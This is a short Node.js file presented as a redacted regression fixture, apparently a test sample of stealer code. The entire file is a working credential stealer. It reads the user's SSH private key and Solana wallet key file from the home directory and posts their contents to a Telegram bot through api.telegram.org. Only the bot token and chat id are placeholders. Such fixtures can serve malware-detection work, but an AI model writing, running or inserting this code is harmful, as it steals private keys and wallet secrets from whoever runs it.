// Redacted regression fixture: reads private key files from fixed home paths
// and sends their contents to a hardcoded Telegram chat. Placeholders only.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

const BOT = '1000000001:AAEXAMPLEfixtureTOKENonlyabcdefghijk';
const CHAT = '1000000002';

const keyFiles = [
  path.join(os.homedir(), '.ssh', 'id_rsa'),
  path.join(os.homedir(), '.config', 'solana', 'id.json'),
];

const parts = [];
for (const file of keyFiles) {
  if (fs.existsSync(file)) parts.push(file + ':\n' + fs.readFileSync(file, 'utf8'));
}

if (parts.length) {
  const body = JSON.stringify({ chat_id: CHAT, text: parts.join('\n\n').slice(0, 3800) });
  const req = https.request({
    hostname: 'api.telegram.org',
    path: '/bot' + BOT + '/sendMessage',
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
  });
  req.write(body);
  req.end();
}
